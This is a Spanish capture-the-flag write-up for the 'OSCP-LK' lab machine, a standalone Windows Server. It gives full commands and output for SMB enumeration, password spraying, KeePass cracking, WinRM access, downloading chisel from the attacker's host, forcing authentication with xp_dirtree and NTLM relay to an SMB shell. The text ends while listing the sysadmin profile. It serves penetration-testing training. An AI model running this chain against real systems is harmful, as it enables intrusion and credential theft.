# Writeup: OSCP-LK (HackSmarter — Fácil)

OSCP-LK es una máquina **Fácil** que simula un servidor **Windows Server 2022 standalone (workgroup)**, sin controlador de dominio ni servicios de Active Directory. La cadena de compromiso comienza con **acceso anónimo a SMB** que permite enumerar el share `HR`, donde se filtran credenciales temporales para nuevos empleados. Un **password spraying** contra las cuentas locales del servidor compromete `tim.torner`, que tiene acceso de lectura al share `IT`. En dicho share se encuentra una base de datos **KeePass** (`Database.kdb`) cuya contraseña maestra se crackea con `john`, revelando las credenciales de `fred.green`. Este usuario tiene acceso WinRM y permisos de escritura en `IT`. Desde la shell de `fred.green`, se enumera el servicio **MSSQL** en el puerto 1433. Aprovechando la autenticación Windows local de MSSQL, se ejecuta `xp_dirtree` para forzar al servicio a autenticarse contra nuestra máquina, capturando el hash NTLMv2 de la cuenta local `sysadmin`. Como el crackeo falla, se utiliza **NTLM relay** (`ntlmrelayx`) para retransmitir la autenticación al propio servidor SMB y obtener una **shell interactiva SMB** como `sysadmin`. Desde ella se accede al perfil de `sysadmin` y se localiza un acceso directo `ssh.lnk` que contiene credenciales del administrador. Finalmente, con esas credenciales se obtiene la flag de root.

---

## Fase 1: Reconocimiento

Escaneo de puertos completo:

```bash
sudo nmap -sS --min-rate 500 -p- -Pn -n -vv 10.0.18.214 -oG allPorts
```

**Resultado:**

```
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-06 12:04 -0500
Initiating SYN Stealth Scan at 12:04
Scanning 10.0.18.214 [65535 ports]
Discovered open port 445/tcp on 10.0.18.214
Discovered open port 135/tcp on 10.0.18.214
Discovered open port 139/tcp on 10.0.18.214
Discovered open port 3389/tcp on 10.0.18.214
Discovered open port 5985/tcp on 10.0.18.214
SYN Stealth Scan Timing: About 26.78% done; ETC: 12:05 (0:01:24 remaining)
SYN Stealth Scan Timing: About 51.93% done; ETC: 12:07 (0:01:45 remaining)
Completed SYN Stealth Scan at 12:07, 211.92s elapsed (65535 total ports)
Nmap scan report for 10.0.18.214
Host is up, received user-set (0.089s latency).
Scanned at 2026-12-06 12:04:03 EST for 212s
Not shown: 65530 filtered tcp ports (no-response)
PORT     STATE SERVICE       REASON
135/tcp  open  msrpc         syn-ack ttl 126
139/tcp  open  netbios-ssn   syn-ack ttl 126
445/tcp  open  microsoft-ds  syn-ack ttl 126
3389/tcp open  ms-wbt-server syn-ack ttl 126
5985/tcp open  wsman         syn-ack ttl 126

Read data files from: /usr/share/nmap
Nmap done: 1 IP address (1 host up) scanned in 211.98 seconds
           Raw packets sent: 131219 (5.774MB) | Rcvd: 128 (5.632KB)
```

Escaneo de servicios y versiones:

```bash
nmap -sCV -p 135,139,445,3389,5985 10.0.18.214 -oN targeted
```

**Resultado:**

```
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-06 12:11 -0500
Nmap scan report for 10.0.18.214
Host is up (0.096s latency).

PORT     STATE SERVICE       VERSION
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds?
3389/tcp open  ms-wbt-server Microsoft Terminal Services
|_ssl-date: 2026-12-06T17:12:09+00:00; -1s from scanner time.
| rdp-ntlm-info:
|   Target_Name: WIN-0MTGMLVOBBO
|   NetBIOS_Domain_Name: WIN-0MTGMLVOBBO
|   NetBIOS_Computer_Name: WIN-0MTGMLVOBBO
|   DNS_Domain_Name: WIN-0MTGMLVOBBO
|   DNS_Computer_Name: WIN-0MTGMLVOBBO
|   Product_Version: 10.0.20348
|_  System_Time: 2026-12-06T17:11:50+00:00
| ssl-cert: Subject: commonName=WIN-0MTGMLVOBBO
| Not valid before: 2026-08-29T19:25:58
|_Not valid after:  2027-02-28T19:25:58
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled but not required
| smb2-time:
|   date: 2026-12-06T17:11:50
|_  start_date: N/A

Service detection performed. Please report any incorrect results at https://nmap.org/report/ .
Nmap done: 1 IP address (1 host up) scanned in 34.02 seconds
```

**Observaciones clave:**

- **Windows Server 2022 standalone (workgroup)**. El `NetBIOS_Domain_Name`, `DNS_Domain_Name` y `Target_Name` son todos `WIN-0MTGMLVOBBO`, es decir, el **mismo nombre del host**, patrón típico de un servidor Windows sin unir a un dominio (el sufijo aleatorio lo genera Windows en la instalación).
- **No hay puertos de Active Directory**: sin Kerberos (88), sin LDAP (389/636), sin Global Catalog (3268/3269). Esto confirma que **no existe un dominio**: las cuentas son **locales** y se almacenan en la base de datos SAM del propio servidor.
- **SMB (445)**, **WinRM (5985)** y **RDP (3389)** abiertos.
- **SMB signing no requerido** → posible NTLM relay.

---

## Fase 2: Enumeración SMB anónima y share HR

Acceso como invitado:

```bash
nxc smb 10.0.18.214 -u 'guest' -p ''
```

**Resultado:**

```
SMB         10.0.18.214     445    WIN-0MTGMLVOBBO  [*] Windows Server 2022 Build 20348 x64 (name:WIN-0MTGMLVOBBO) (domain:WIN-0MTGMLVOBBO) (signing:True) (SMBv1:None)
SMB         10.0.18.214     445    WIN-0MTGMLVOBBO  [+] WIN-0MTGMLVOBBO\guest:
```

Enumeramos shares:

```bash
nxc smb 10.0.18.214 -u 'guest' -p '' --shares
```

**Resultado:**

```
SMB         10.0.18.214     445    WIN-0MTGMLVOBBO  [*] Windows Server 2022 Build 20348 x64 (name:WIN-0MTGMLVOBBO) (domain:WIN-0MTGMLVOBBO) (signing:True) (SMBv1:None)
SMB         10.0.18.214     445    WIN-0MTGMLVOBBO  [+] WIN-0MTGMLVOBBO\guest:
SMB         10.0.18.214     445    WIN-0MTGMLVOBBO  [*] Enumerated shares
SMB         10.0.18.214     445    WIN-0MTGMLVOBBO  Share           Permissions     Remark
SMB         10.0.18.214     445    WIN-0MTGMLVOBBO  -----           -----------     ------
SMB         10.0.18.214     445    WIN-0MTGMLVOBBO  ADMIN$                          Remote Admin
SMB         10.0.18.214     445    WIN-0MTGMLVOBBO  C$                              Default share
SMB         10.0.18.214     445    WIN-0MTGMLVOBBO  HR              READ
SMB         10.0.18.214     445    WIN-0MTGMLVOBBO  IPC$            READ            Remote IPC
SMB         10.0.18.214     445    WIN-0MTGMLVOBBO  IT
```

**Hallazgo:** el share `HR` es de lectura anónima. Descargamos su contenido:

```bash
smbclient //10.0.18.214/HR -U 'guest%'
```

**Resultado:**

```
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Thu May 21 13:00:14 2026
  ..                                DHS        0  Sun Aug 30 15:26:19 2026
  employees.eml                       A      384  Thu May 21 12:14:17 2026
  New_Employees.pdf                   A    20539  Thu May 21 11:50:17 2026
  PerformanceReport.pdf               A    39619  Thu May 21 12:20:15 2026
  Recommendation.doc                  A    60416  Thu May 21 12:22:51 2026

                9534719 blocks of size 4096. 5695752 blocks available
smb: \> prompt OFF
smb: \> recurse ON
smb: \> mget *
getting file \employees.eml of size 384 as employees.eml (0.9 KiloBytes/sec) (average 0.9 KiloBytes/sec)
getting file \New_Employees.pdf of size 20539 as New_Employees.pdf (30.0 KiloBytes/sec) (average 18.9 KiloBytes/sec)
getting file \PerformanceReport.pdf of size 39619 as PerformanceReport.pdf (83.6 KiloBytes/sec) (average 38.3 KiloBytes/sec)
getting file \Recommendation.doc of size 60416 as Recommendation.doc (133.5 KiloBytes/sec) (average 59.5 KiloBytes/sec)
```

**Contenido de `employees.eml`:**

```bash
cat employees.eml
```

```
From: Fred Green <fred.green@megacorp.com>
To: Lynda Smith <lynda.smith@megacorp.com>
Subject: Employees
Date: Thu, 21 May 2026 10:15:00 -0600
MIME-Version: 1.0
Content-Type: text/plain; charset="UTF-8"
Content-Transfer-Encoding: 7bit

Accounts for new employees have been set up, temporary password is MegaCorp2026!

They will have to change the password once they login.
```

**Hallazgo:** contraseña temporal **`MegaCorp2026!`** para nuevos empleados.

**Contenido de `New_Employees.pdf`:**

```
- Alvin Glein, Finance
- Jen Daya, Data Analyst
- Tim Torner, Junior Helpdesk
- Jose Castillo, Sales
```

**Hallazgo:** nombres de cuatro nuevos empleados. Siguiendo el patrón de correo (`nombre.apellido`), generamos los posibles usuarios locales:

```bash
alvin.glein
jen.daya
tim.torner
jose.castillo
```

---

## Fase 3: Password spraying contra cuentas locales

Probamos la contraseña temporal contra los usuarios generados. El ataque se dirige contra las **cuentas locales del servidor** (autenticación NTLM contra el SAM local), no contra un dominio:

```bash
nxc smb 10.0.18.214 -u usernames.txt -p 'MegaCorp2026!' --continue-on-success
```

**Resultado:**

```
SMB         10.0.18.214     445    WIN-0MTGMLVOBBO  [*] Windows Server 2022 Build 20348 x64 (name:WIN-0MTGMLVOBBO) (domain:WIN-0MTGMLVOBBO) (signing:True) (SMBv1:None)
SMB         10.0.18.214     445    WIN-0MTGMLVOBBO  [+] WIN-0MTGMLVOBBO\alvin.glein:MegaCorp2026! (Guest)
SMB         10.0.18.214     445    WIN-0MTGMLVOBBO  [+] WIN-0MTGMLVOBBO\jen.daya:MegaCorp2026! (Guest)
SMB         10.0.18.214     445    WIN-0MTGMLVOBBO  [+] WIN-0MTGMLVOBBO\tim.torner:MegaCorp2026!
SMB         10.0.18.214     445    WIN-0MTGMLVOBBO  [+] WIN-0MTGMLVOBBO\jose.castillo:MegaCorp2026!
```

**Hallazgo:** `tim.torner` y `jose.castillo` son válidos. Como `tim.torner` es **Junior Helpdesk**, comprobamos si tiene acceso al share `IT`:

```bash
nxc smb 10.0.18.214 -u 'jose.castillo' -p 'MegaCorp2026!' --shares
```

**Resultado:**

```
SMB         10.0.18.214     445    WIN-0MTGMLVOBBO  [*] Windows Server 2022 Build 20348 x64 (name:WIN-0MTGMLVOBBO) (domain:WIN-0MTGMLVOBBO) (signing:True) (SMBv1:None)
SMB         10.0.18.214     445    WIN-0MTGMLVOBBO  [+] WIN-0MTGMLVOBBO\jose.castillo:MegaCorp2026!
SMB         10.0.18.214     445    WIN-0MTGMLVOBBO  [*] Enumerated shares
SMB         10.0.18.214     445    WIN-0MTGMLVOBBO  Share           Permissions     Remark
SMB         10.0.18.214     445    WIN-0MTGMLVOBBO  -----           -----------     ------
SMB         10.0.18.214     445    WIN-0MTGMLVOBBO  ADMIN$                          Remote Admin
SMB         10.0.18.214     445    WIN-0MTGMLVOBBO  C$                              Default share
SMB         10.0.18.214     445    WIN-0MTGMLVOBBO  HR              READ
SMB         10.0.18.214     445    WIN-0MTGMLVOBBO  IPC$            READ            Remote IPC
SMB         10.0.18.214     445    WIN-0MTGMLVOBBO  IT
```

```bash
nxc smb 10.0.18.214 -u 'tim.torner' -p 'MegaCorp2026!' --shares
```

**Resultado:**

```
SMB         10.0.18.214     445    WIN-0MTGMLVOBBO  [*] Windows Server 2022 Build 20348 x64 (name:WIN-0MTGMLVOBBO) (domain:WIN-0MTGMLVOBBO) (signing:True) (SMBv1:None)
SMB         10.0.18.214     445    WIN-0MTGMLVOBBO  [+] WIN-0MTGMLVOBBO\tim.torner:MegaCorp2026!
SMB         10.0.18.214     445    WIN-0MTGMLVOBBO  [*] Enumerated shares
SMB         10.0.18.214     445    WIN-0MTGMLVOBBO  Share           Permissions     Remark
SMB         10.0.18.214     445    WIN-0MTGMLVOBBO  -----           -----------     ------
SMB         10.0.18.214     445    WIN-0MTGMLVOBBO  ADMIN$                          Remote Admin
SMB         10.0.18.214     445    WIN-0MTGMLVOBBO  C$                              Default share
SMB         10.0.18.214     445    WIN-0MTGMLVOBBO  HR              READ
SMB         10.0.18.214     445    WIN-0MTGMLVOBBO  IPC$            READ            Remote IPC
SMB         10.0.18.214     445    WIN-0MTGMLVOBBO  IT              READ
```

**Hallazgo:** `tim.torner` puede leer el share `IT`. Accedemos:

```bash
smbclient //10.0.18.214/IT -U 'tim.torner%MegaCorp2026!'
```

**Resultado:**

```
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Thu May 21 13:24:31 2026
  ..                                DHS        0  Sun Aug 30 15:26:19 2026
  cisco_b_install-guide.pdf           A  2659594  Thu May 21 12:26:50 2026
  Database.kdb                        A     1996  Thu May 21 13:44:38 2026
  Exchange_migration.pdf              A   450593  Thu May 21 12:29:34 2026
  PsExec64.exe                        A   833472  Tue Apr 11 19:16:08 2023
  putty.exe                           A  1483040  Wed Dec 13 10:04:34 2023
  readerdc_es_xa_crd_install.exe      A  1202680  Fri Dec 21 20:27:28 2018
  Service proposal.pdf                A    90831  Thu May 21 12:25:06 2026

                9534719 blocks of size 4096. 5696009 blocks available
```

**Hallazgo:** `Database.kdb` es una base de datos de **KeePass**. La descargamos.

---

## Fase 4: Crackeo de KeePass y acceso como `fred.green`

Extraemos el hash de la base KeePass y lo crackeamos:

```bash
keepass2john Database.kdb > hash.keepass
john --wordlist=/usr/share/wordlists/rockyou.txt hash.keepass
```

**Resultado:**

```
Using default input encoding: UTF-8
Loaded 1 password hash (KeePass [AES/Argon2 256/256 AVX2])
Cost 1 (t (rounds)) is 600000 for all loaded hashes
Cost 2 (m) is 0 for all loaded hashes
Cost 3 (p) is 0 for all loaded hashes
Cost 4 (KDF [0=Argon2d 2=Argon2id 3=AES]) is 3 for all loaded hashes
Will run 7 OpenMP threads
Note: Passwords longer than 41 [worst case UTF-8] to 124 [ASCII] rejected
Press 'q' or Ctrl-C to abort, 'h' for help, almost any other key for status
princess         (Database.kdb)
1g 0:00:00:00 DONE (2026-12-06 12:45) 14.29g/s 100.00p/s 100.00c/s 100.00C/s 123456..1234567
Use the "--show" option to display all of the cracked passwords reliably
Session completed
```

**Hallazgo:** la contraseña maestra es `princess`. Abrimos la base (con `keepassxc` o similar) y obtenemos:

```
Fred Green: 7ERRI9Q0YEfvJYF
testaccount: noodlebooger90000
legacyadmin: hrCrazh5zKagLPQiD6wM
```

Verificamos las credenciales de `fred.green`:

```bash
nxc smb 10.0.18.214 -u 'fred.green' -p '7ERRI9Q0YEfvJYF'
```

**Resultado:**

```
SMB         10.0.18.214     445    WIN-0MTGMLVOBBO  [*] Windows Server 2022 Build 20348 x64 (name:WIN-0MTGMLVOBBO) (domain:WIN-0MTGMLVOBBO) (signing:True) (SMBv1:None)
SMB         10.0.18.214     445    WIN-0MTGMLVOBBO  [+] WIN-0MTGMLVOBBO\fred.green:7ERRI9Q0YEfvJYF
```

```bash
nxc smb 10.0.18.214 -u 'fred.green' -p '7ERRI9Q0YEfvJYF' --shares
```

**Resultado:**

```
SMB         10.0.18.214     445    WIN-0MTGMLVOBBO  [*] Windows Server 2022 Build 20348 x64 (name:WIN-0MTGMLVOBBO) (domain:WIN-0MTGMLVOBBO) (signing:True) (SMBv1:None)
SMB         10.0.18.214     445    WIN-0MTGMLVOBBO  [+] WIN-0MTGMLVOBBO\fred.green:7ERRI9Q0YEfvJYF
SMB         10.0.18.214     445    WIN-0MTGMLVOBBO  [*] Enumerated shares
SMB         10.0.18.214     445    WIN-0MTGMLVOBBO  Share           Permissions     Remark
SMB         10.0.18.214     445    WIN-0MTGMLVOBBO  -----           -----------     ------
SMB         10.0.18.214     445    WIN-0MTGMLVOBBO  ADMIN$                          Remote Admin
SMB         10.0.18.214     445    WIN-0MTGMLVOBBO  C$                              Default share
SMB         10.0.18.214     445    WIN-0MTGMLVOBBO  HR              READ
SMB         10.0.18.214     445    WIN-0MTGMLVOBBO  IPC$            READ            Remote IPC
SMB         10.0.18.214     445    WIN-0MTGMLVOBBO  IT              READ,WRITE
```

```bash
nxc winrm 10.0.18.214 -u 'fred.green' -p '7ERRI9Q0YEfvJYF'
```

**Resultado:**

```
WINRM       10.0.18.214     5985   WIN-0MTGMLVOBBO  [*] Windows Server 2022 Build 20348 (name:WIN-0MTGMLVOBBO) (domain:WIN-0MTGMLVOBBO)
WINRM       10.0.18.214     5985   WIN-0MTGMLVOBBO  [+] WIN-0MTGMLVOBBO\fred.green:7ERRI9Q0YEfvJYF (Pwn3d!)
```

**Hallazgo:** `fred.green` es una **cuenta local** con acceso WinRM y permisos de **escritura** en `IT`. Accedemos por WinRM:

```bash
evil-winrm -u 'fred.green' -p '7ERRI9Q0YEfvJYF' -i 10.0.18.214
```

**Resultado:**

```
Evil-WinRM shell v4.1

Info: Establishing connection to remote endpoint
Info: Connection successful
*Evil-WinRM* PS C:\Users\fred.green\Documents> cd ..
*Evil-WinRM* PS C:\Users\fred.green> tree /f
Folder PATH listing
Volume serial number is 9CE5-D8BE
C:.
+---Desktop
¦       user.txt
¦
+---Documents
+---Downloads
+---Favorites
+---Links
+---Music
+---Pictures
+---Saved Games
+---Videos
```

Leemos la flag de usuario (en `C:\Users\fred.green\Desktop\user.txt`).

---

## Fase 5: Enumeración post-explotación y descubrimiento de MSSQL

Desde la shell de `fred.green`, enumeramos los directorios de `C:\`:

```powershell
*Evil-WinRM* PS C:\> ls
```

**Resultado:**

```
    Directory: C:\

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d-----         5/21/2026  10:00 AM                HR
d-----         12/6/2026   9:52 AM                IT
d-----          5/8/2021   1:20 AM                PerfLogs
d-r---         8/30/2026  12:18 PM                Program Files
d-----         5/21/2026  11:18 AM                Program Files (x86)
d-----         5/21/2026  11:01 AM                SQL2025
d-r---         5/22/2026   9:36 AM                Users
d-----         8/30/2026  12:26 PM                Windows
```

Intentamos acceder a `C:\SQL2025`:

```powershell
*Evil-WinRM* PS C:\> cd "C:/SQL2025/"
*Evil-WinRM* PS C:\SQL2025> dir
```

**Resultado:**

```
Access to the path 'C:\SQL2025' is denied.
At line:1 char:1
+ dir
+ ~~
    + CategoryInfo          : PermissionDenied: (C:\SQL2025:String) [Get-ChildItem], UnauthorizedAccessException
    + FullyQualifiedErrorId : DirUnauthorizedAccessError,Microsoft.PowerShell.Commands.GetChildItemCommand
```

**Hallazgo:** el directorio `C:\SQL2025` está denegado para `fred.green`, lo que sugiere que MSSQL corre bajo otra cuenta local (probablemente `sysadmin`).

Enumeramos los puertos en escucha:

```powershell
netstat -ano
```

**Resultado (extracto):**

```
Active Connections

  Proto  Local Address          Foreign Address        State           PID
  TCP    0.0.0.0:135            0.0.0.0:0              LISTENING       896
  TCP    0.0.0.0:445            0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:1433           0.0.0.0:0              LISTENING       3552
  TCP    0.0.0.0:3389           0.0.0.0:0              LISTENING       540
  TCP    0.0.0.0:5985           0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:47001          0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:49664          0.0.0.0:0              LISTENING       680
  TCP    0.0.0.0:49665          0.0.0.0:0              LISTENING       528
  TCP    0.0.0.0:49666          0.0.0.0:0              LISTENING       1184
  TCP    0.0.0.0:49667          0.0.0.0:0              LISTENING       1584
  TCP    0.0.0.0:49668          0.0.0.0:0              LISTENING       1628
  TCP    0.0.0.0:49669          0.0.0.0:0              LISTENING       2828
  TCP    0.0.0.0:49689          0.0.0.0:0              LISTENING       3552
  TCP    0.0.0.0:49700          0.0.0.0:0              LISTENING       660
```

**Hallazgo:** MSSQL escucha en el puerto 1433.

Para acceder a MSSQL, montamos un túnel SOCKS con **Chisel**. Primero averiguamos la arquitectura del host:

```powershell
*Evil-WinRM* PS C:\> $env:PROCESSOR_ARCHITECTURE
AMD64
```

Descargamos Chisel desde nuestra máquina:

```powershell
*Evil-WinRM* PS C:\Users\fred.green\Documents> wget http://10.200.134.109:8000/chisel.exe -o c.exe
*Evil-WinRM* PS C:\Users\fred.green\Documents> ls
```

**Resultado:**

```
    Directory: C:\Users\fred.green\Documents

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----         12/6/2026  10:29 AM       11954176 c.exe
```

Iniciamos el servidor Chisel en Kali:

```bash
chisel server -p 8000 --reverse --socks5
```

**Resultado:**

```
2026/12/06 13:30:58 server: Reverse tunnelling enabled
2026/12/06 13:30:58 server: Fingerprint ycvCQwT/Yn2Opaw7nvSCU4s8SmkJuf3ODQJtmrFML2U=
2026/12/06 13:30:58 server: Listening on http://0.0.0.0:8000
```

Ejecutamos Chisel en el objetivo:

```powershell
*Evil-WinRM* PS C:\Users\fred.green\Documents> .\c.exe client 10.200.134.109:8000 R:socks
```

**Resultado:**

```
2026/12/06 10:32:16 client: Connecting to ws://10.200.134.109:8000
2026/12/06 10:32:17 client: Connected (Latency 88.9737ms)
```

En el servidor Chisel:

```
2026/12/06 13:32:17 server: session#1: Client version (1.12.0) differs from server version (1.13.0-0kali1)
2026/12/06 13:32:17 server: session#1: Open (user=- addr=10.0.18.214:50078 remotes=R:127.0.0.1:1080:socks)
2026/12/06 13:32:17 server: session#1: tun: proxy#R:127.0.0.1:1080=>socks: Listening
```

**Hallazgo:** se establece un proxy SOCKS en `127.0.0.1:1080`.

---

## Fase 6: Acceso a MSSQL y captura del hash NTLM de `sysadmin`

Con el túnel activo, nos conectamos a MSSQL usando **autenticación Windows local** (NTLM contra el SAM del servidor, ya que `fred.green` es una cuenta local):

```bash
proxychains impacket-mssqlclient fred.green:7ERRI9Q0YEfvJYF@10.0.18.214 -windows-auth
```

**Resultado:**

```
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] DLL init: proxychains-ng 4.17
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[proxychains] Strict chain  ...  127.0.0.1:1080  ...  10.0.18.214:1433  ...  OK
[*] Encryption required, switching to TLS
[*] ENVCHANGE(DATABASE): Old Value: master, New Value: master
[*] ENVCHANGE(LANGUAGE): Old Value: , New Value: us_english
[*] ENVCHANGE(PACKETSIZE): Old Value: 4096, New Value: 16192
[*] INFO(WIN-0MTGMLVOBBO\SQLEXPRESS): Line 1: Changed database context to 'master'.
[*] INFO(WIN-0MTGMLVOBBO\SQLEXPRESS): Line 1: Changed language setting to us_english.
[*] ACK: Result: 1 - Microsoft SQL Server  (17.0.1000)
[!] Press help for extra shell commands
SQL (WIN-0MTGMLVOBBO\fred.green  guest@master)>
```

**Hallazgo:** tenemos acceso a MSSQL como `fred.green`. El servicio MSSQL se ejecuta bajo la cuenta local `sysadmin`, lo que nos permite usar procedimientos almacenados extendidos.

Iniciamos **Responder** en Kali para capturar la autenticación:

```bash
sudo responder -I tun0
```

**Resultado (extracto):**

```
    .----.-----.-----.-----.-----.-----.--|  |.-----.----.
    |   _|  -__|__ --|  _  |  _  |     |  _  ||  -__|   _|
    |__| |_____|_____|   __|_____|__|__|_____||_____|__|
                     |__|

[+] Poisoners:
    LLMNR                      [ON]
    NBT-NS                     [ON]
    MDNS                       [ON]
    DNS                        [ON]
    DHCP                       [OFF]
    DHCPv6                     [OFF]

[+] Servers:
    HTTP server                [ON]
    HTTPS server               [ON]
    WPAD proxy                 [OFF]
    Auth proxy                 [OFF]
    SMB server                 [ON]
    Kerberos server            [ON]
    SQL server                 [ON]
    FTP server                 [ON]
    IMAP server                [ON]
    POP3 server                [ON]
```

En la consola de MSSQL, ejecutamos `xp_dirtree` apuntando a nuestra máquina:

```sql
xp_dirtree \\10.200.134.109\test
```

**Resultado:**

```
subdirectory   depth   file
------------   -----   ----
```

**Resultado en Responder:**

```
[+] Listening for events...

[!] Error starting UDP server on port 5355, check permissions or other servers running.
[!] Error starting UDP server on port 5353, check permissions or other servers running.
[SMB] NTLMv2-SSP Client   : 10.0.18.214
[SMB] NTLMv2-SSP Username : WIN-0MTGMLVOBBO\sysadmin
[SMB] NTLMv2-SSP Hash     : sysadmin::WIN-0MTGMLVOBBO:6a104fa440babcd7:F7269B8F93A347655E9A8E9A96CD3CFE:0101000000000000005D3DCF8685DD01CFADFB3F33DC79E50000000002000800550056005500320001001E00570049004E002D00450057004E004500390034004A00310038004300320004003400570049004E002D00450057004E004500390034004A0031003800430032002E0055005600550032002E004C004F00430041004C000300140055005600550032002E004C004F00430041004C000500140055005600550032002E004C004F00430041004C0007000800005D3DCF8685DD01060004000200000008003000300000000000000000000000003000009FF4BB19DAAF4B45A44F166AC02A752D85F9B417B51DD22D9444D7902362889F0A001000000000000000000000000000000000000900260063006900660073002F00310030002E003200300030002E003100330034002E003100300039000000000000000000
```

**Hallazgo:** hemos capturado el hash NetNTLMv2 de la cuenta local `sysadmin`. El crackeo por diccionario con `rockyou.txt` no tuvo éxito, por lo que optamos por **retransmitir** la autenticación.

---

## Fase 7: Relay NTLM y obtención de shell SMB como `sysadmin`

Como no podemos crackear el hash, usamos **NTLM relay** para retransmitir la autenticación de `sysadmin` al propio servidor SMB del objetivo. Esto es posible porque **SMB signing no es requerido**.

Detenemos Responder (para liberar el puerto 445) e iniciamos `ntlmrelayx` apuntando al objetivo:

```bash
impacket-ntlmrelayx -t 10.0.18.214 -smb2support -i
```

**Resultado:**

```
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Protocol Client SMB loaded..
[*] Protocol Client DCSYNC loaded..
[*] Protocol Client MSSQL loaded..
[*] Protocol Client SMTP loaded..
[*] Protocol Client RPC loaded..
[*] Protocol Client HTTPS loaded..
[*] Protocol Client HTTP loaded..
[*] Protocol Client LDAP loaded..
[*] Protocol Client LDAPS loaded..
[*] Protocol Client IMAP loaded..
[*] Protocol Client IMAPS loaded..
[*] Protocol Client WINRMS loaded..
[*] Running in relay mode to single host
[*] Setting up SMB Server on port 445
[*] Setting up HTTP Server on port 80
[*] Setting up WCF Server on port 9389
[*] Setting up RAW Server on port 6666
[*] Setting up WinRM (HTTP) Server on port 5985
[*] Setting up WinRMS (HTTPS) Server on port 5986
[*] Setting up RPC Server on port 135
[*] Setting up MSSQL Server on port 1433
[*] Setting up RDP Server on port 3389
[*] Multirelay disabled

[*] Servers started, waiting for connections
```

Desde la consola de MSSQL, volvemos a ejecutar `xp_dirtree` para forzar la autenticación:

```sql
xp_dirtree \\10.200.134.109\test
```

**Resultado:**

```
subdirectory   depth   file
------------   -----   ----
```

**Resultado en `ntlmrelayx`:**

```
[*] Servers started, waiting for connections
[*] (SMB): Received connection from 10.0.18.214, attacking target smb://10.0.18.214
[*] (SMB): Authenticating connection from /@10.0.18.214 against smb://10.0.18.214 SUCCEED [1]
[*] smb:///@10.0.18.214 [1] -> Started interactive SMB client shell via TCP on 127.0.0.1:11000
[*] All targets processed!
[*] (SMB): Connection from 10.0.18.214 controlled, but there are no more targets left!
[*] All targets processed!
[*] (SMB): Connection from 10.0.18.214 controlled, but there are no more targets left!
...
```

**Hallazgo:** `ntlmrelayx` ha retransmitido la autenticación de `sysadmin` al servidor SMB y ha abierto una **shell interactiva SMB** en `127.0.0.1:11000`. Nos conectamos a ella:

```bash
nc 127.0.0.1 11000
```

**Resultado:**

```
Type help for list of commands
# 
```

Exploramos el sistema de archivos. Listamos `C$`:

```
# use C$
# ls
```

**Resultado:**

```
drw-rw-rw-          0  Thu May 21 12:15:35 2026 $Recycle.Bin
drw-rw-rw-          0  Thu May 21 12:01:23 2026 Documents and Settings
-rw-rw-rw-      12288  Sun Dec  6 11:55:55 2026 DumpStack.log.tmp
drw-rw-rw-          0  Thu May 21 13:01:41 2026 HR
drw-rw-rw-          0  Sun Dec  6 12:52:35 2026 IT
-rw-rw-rw- 1476395008  Sun Dec  6 11:55:55 2026 pagefile.sys
drw-rw-rw-          0  Thu May 21 13:55:19 2026 PerfLogs
drw-rw-rw-          0  Sun Aug 30 15:18:12 2026 Program Files
drw-rw-rw-          0  Thu May 21 14:18:52 2026 Program Files (x86)
drw-rw-rw-          0  Sun Aug 30 15:24:57 2026 ProgramData
drw-rw-rw-          0  Thu May 21 12:01:31 2026 Recovery
drw-rw-rw-          0  Thu May 21 14:01:33 2026 SQL2025
drw-rw-rw-          0  Thu May 21 12:58:40 2026 System Volume Information
drw-rw-rw-          0  Fri May 22 12:36:11 2026 Users
drw-rw-rw-          0  Sun Aug 30 15:26:09 2026 Windows
```

Accedemos al directorio `Users`:

```
# cd Users
# ls
```

**Resultado:**

```
drw-rw-rw-          0  Fri May 22 12:36:11 2026 .
drw-rw-rw-          0  Sun Aug 30 15:26:19 2026 ..
drw-rw-rw-          0  Fri May 22 10:52:15 2026 Administrator
drw-rw-rw-          0  Thu May 21 13:56:55 2026 All Users
drw-rw-rw-          0  Thu May 21 12:01:23 2026 Default
drw-rw-rw-          0  Thu May 21 13:56:55 2026 Default User
-rw-rw-rw-        174  Thu May 21 13:49:03 2026 desktop.ini
drw-rw-rw-          0  Thu May 21 13:30:38 2026 fred.green
drw-rw-rw-          0  Thu May 21 12:15:09 2026 Public
drw-rw-rw-          0  Fri May 22 11:27:34 2026 sysadmin.WIN-0MTGMLVOBBO
```

Accedemos al perfil de `sysadmin`:

```
# cd sysadmin.WIN-0MTGMLVOBBO
# ls
```

**Resultado:**

```
drw-rw-rw-          0  Fri May 22 11:27:34 2026 .
drw-rw-rw-          0  Fri May 22 12:36:11 2026 ..
drw-rw-rw-          0  Fri May 22 11:27:34 2026 AppData
drw-rw-rw-          0  Fri May 22 11:27:34 2026 Application Data
drw-rw-rw-          0  Fri May 22 11:27:34 2026 Cookies
drw-rw-rw-          0  Fri May 22 11:27:34 2026 Desktop
drw-rw-rw-          0  Fri May 22 12:33:40 2026 Documents
drw-rw-rw-          0  Fri May 22 11:27:34 2026 Downloads
drw-rw-rw-          0  Fri May 22 11:27:34 2026 Favorites
drw-rw-rw-          0  Fri May 22 11:27:34 2026 Links
drw-rw-rw-          0  Fri May 22 11:27:34 2026 Local Settings
drw-rw-rw-          0  Fri May 22 11:27:34 2026 Music
drw-rw-rw-          0  Fri May 22 11:27:34 2026 My Documents
